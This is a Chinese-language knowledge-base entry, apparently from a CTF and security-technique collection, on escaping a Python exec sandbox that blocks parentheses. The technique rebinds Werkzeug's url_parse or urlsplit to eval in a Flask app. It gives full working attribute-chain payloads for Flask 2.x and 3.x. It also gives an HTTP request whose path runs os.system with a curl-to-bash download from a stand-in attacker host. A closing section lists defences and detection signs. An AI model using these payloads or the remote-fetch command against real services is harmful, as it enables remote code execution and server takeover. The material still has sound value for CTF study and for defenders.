---
id: binary-pwn-sandbox-escape-flask-werkzeug-route-func-eval-overwrite
title: exec 沙箱禁括号：把 werkzeug 路由处理函数（url_parse/urlsplit）改写为 eval，借请求路径无括号 RCE
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: pyjail-werkzeug-route-eval-overwrite
tags:
- python
- pyjail
- sandbox-escape
- flask
- werkzeug
- eval
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-12'
verification:
  verified_by: V1078
  verified_at: '2026-12-12T14:06:12+08:00'
  notes: 已对照原文与10图核对：图01-05 展示 handle→make_environ(request_url=url_parse(self.path))→write→send_response 与 uri_to_iri 内 url_parse 调用；图06 悬停显示 werkzeug.urls 全局已被替换为 built-in eval、图07 为 urls.py 中 uri_to_iri 的模块全局引用；图08/09 为 Flask3 make_environ 的 urlsplit 被替换为 eval；图10 触发请求 GET /call system payload 成功。两条属性链 payload、setattr 变体、Flask2/3 函数差异与原文逐字一致；黑名单只拦括号、借框架调用点提供括号的原理表述正确；未填 affected_versions 符合原文仅区分 Flask2/3 函数而未给受影响版本区间的事实
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-flask-werkzeug-route-func-eval-overwrite/
draft: false
kb_aliases:
- Pysandbox2
- Pysandbox2
- url_parse 覆盖为 eval
- urlsplit 覆盖为 eval
- werkzeug 函数覆盖
- Flask 沙箱逃逸
---

## 一句话结论

`exec(cmd, {'app': app})` 且黑名单只拦括号、导致无法写函数调用时，可用纯属性/下标链从 `request` 对象摸到 `sys.modules`，把 Flask 2.x 的 `werkzeug.urls.url_parse`（或 Flask 3.x 的 `werkzeug.serving.urlsplit`）重新绑定为 `eval`；随后任何正常 HTTP 请求到达时，werkzeug 会用**攻击者可控的请求路径**调用该函数，路径字符串被当作 Python 表达式执行，从而无需在 payload 里写括号即可完成命令执行。

## 原理

- 沙箱的执行环境是 `exec(cmd, {'app': app})`，过滤 `'(' in cmd or ')' in cmd`：这不禁止赋值、属性访问、下标和字符串，只禁止了"调用函数"的语法。
- 绕过思路不是补出括号，而是**借用框架自己的调用点**：找一个"框架在处理每个请求时，会拿攻击者可控输入作为参数去调用"的函数，把它的模块级名字绑定替换成 `eval`。这样括号由框架代码提供，攻击者只负责传入表达式字符串。
- 找落点：任意函数的 `__globals__` 都能摸到 `__loader__`、`__builtins__`、`sys` 等；沿 loader 的 `__class__.__weakref__.__objclass__.contents`、`exec_module.__globals__`、`_bootstrap_external._bootstrap.sys.modules` 一路访问，即可取到任意已加载模块并改写其属性。示例（Flask 2.x）：
  `request.__class__._get_current_object.__globals__['__loader__'].__class__.__weakref__.__objclass__.contents.__globals__['__loader__'].exec_module.__globals__['_bootstrap_external']._bootstrap.sys.modules['werkzeug.urls'].url_parse=eval`
- 为什么要选 `uri_to_iri` 里的那次调用：`werkzeug.serving.make_environ` 中的 `url_parse(self.path)` 使用的是 serving 模块自己导入的引用，覆盖 urls 模块全局不影响它；而 `werkzeug.urls.uri_to_iri` 在函数体内从**本模块全局**解析 `url_parse`，调用时拿到的是被替换后的 `eval`。这验证了"覆盖的是模块作用域里的名字绑定，不是整个函数的所有引用"。
- Flask 3.x 中 `make_environ` 直接 `request_url = urlsplit(self.path)`，因此把 `sys.modules['werkzeug.serving'].urlsplit` 赋值为 `eval` 后，请求路径同样被 eval。
- 触发请求即普通 GET，路径就是 Python 表达式，例如 `GET /__import__('os').system('curl${IFS}ip/bash.html|bash')`；`${IFS}` 用来在 shell 命令里代替空格。

## 触发条件

- 存在 `exec`/`eval` 代码执行点，黑名单只挡括号等少数符号，且执行 globals 暴露了 Flask 的 `app`/`request` 或任意可达 `sys.modules` 的对象；
- 目标使用 Flask/Werkzeug（Flask 2.x 对应 `werkzeug.urls.url_parse`，Flask 3.x 对应 `werkzeug.serving.urlsplit`）；
- 服务端在每次请求处理链中会调用被覆盖的函数，且参数包含攻击者可控的 path/URL；
- 攻击者能发送任意请求路径（必要时对表达式做 URL 编码）。

## 利用步骤

1. 确认过滤规则与 exec globals：能赋值、能下标、能字符串即可。
2. 用属性链从 `request`/`app` 走到 `sys.modules`，定位 `werkzeug.urls`（Flask 2.x）或 `werkzeug.serving`（Flask 3.x）。
3. 直接赋值覆盖为 `eval`（整条 payload 不含括号）：
   - Flask 2.x：`...sys.modules['werkzeug.urls'].url_parse=eval`
   - Flask 3.x：`...sys.modules['werkzeug.serving'].urlsplit=eval`
4. 发送路径为待执行表达式的 HTTP 请求；werkzeug 处理请求时会以路径为参数调用 eval，执行表达式。
5. 用 `__import__('os').system(...)` 或 `curl|bash` 反弹验证回连；空格用 `${IFS}`，引号/特殊字符按需 URL 编码。

## PoC

```python
# Flask 2.x：从 request 对象链到 werkzeug.urls，覆盖 url_parse 为 eval
request.__class__._get_current_object.__globals__['__loader__'].__class__.__weakref__.__objclass__.contents.__globals__['__loader__'].exec_module.__globals__['_bootstrap_external']._bootstrap.sys.modules['werkzeug.urls'].url_parse=eval

# Flask 3.x：覆盖 werkzeug.serving.urlsplit 为 eval
app.__class__.__weakref__.__objclass__._get_exc_class_and_code.__globals__['__loader__'].__class__._cache_bytecode.__globals__['sys'].modules['werkzeug.serving'].urlsplit=eval

# 等价写法（setattr）
setattr(app.__class__.__weakref__.__objclass__._get_exc_class_and_code.__globals__['__loader__'].__class__._cache_bytecode.__globals__['sys'].modules['werkzeug.serving'],"urlsplit",eval)
```

```http
GET /__import__('os').system('curl${IFS}attacker/bash.html|bash') HTTP/1.1
Host: target:8088
```

覆盖成功后，该请求路径被 `eval`，表达式执行（原文以 curl 管道 bash 验证）。

## 变体与关联

- 变体：`setattr(module,"urlsplit",eval)` 与下标赋值等价；文章指出"原型链污染不能污染成方法"的限制主要来自 JSON 传参必须加双引号，直接代码构造则不受限。
- 变体：凡是请求处理链里"把 path/URL/query 当参数、且在模块全局解析名字"的函数（如 `uri_to_iri`、`url_unquote`、框架自定义解析器）都可作为覆盖落点。
- 关联：属性链与 `__globals__` 遍历基础见 [[binary-pwn-sandbox-escape-python-jail-subclass-traversal]]、[[binary-pwn-sandbox-escape-pyjail-globals-leak-module-secret]]；eval 黑名单过滤绕过见 [[binary-pwn-sandbox-escape-python-eval-filter-bypass]]。
- 边界：若黑名单同时拦截赋值/下划线/引号，需要先寻找其它 primitive；exec globals 中若没有可达 loader/sys 的对象则需先常规逃逸；Flask/Werkzeug 版本与目标函数不匹配时覆盖不生效。

## 检测与防御

- 不要对不可信输入使用 `exec`/`eval`；沙箱应使用 AST 白名单（禁止赋值、Import、Attribute 链）或独立进程 + 系统级隔离，并只暴露最小核心对象。
- 不要在 exec globals 中放入 Flask `app`/`request` 等带完整对象图的实例。
- 运行时完整性：对 werkzeug 关键函数对象做指纹/一致性校验，或使用不可变模块代理，发现被替换即告警。
- 检测：HTTP 请求路径/URI 中出现 `__import__`、`system(`、`eval`、大量下划线属性链等 Python 语法特征；服务进程内 `url_parse`/`urlsplit` 指向内建 `eval` 的异常状态。
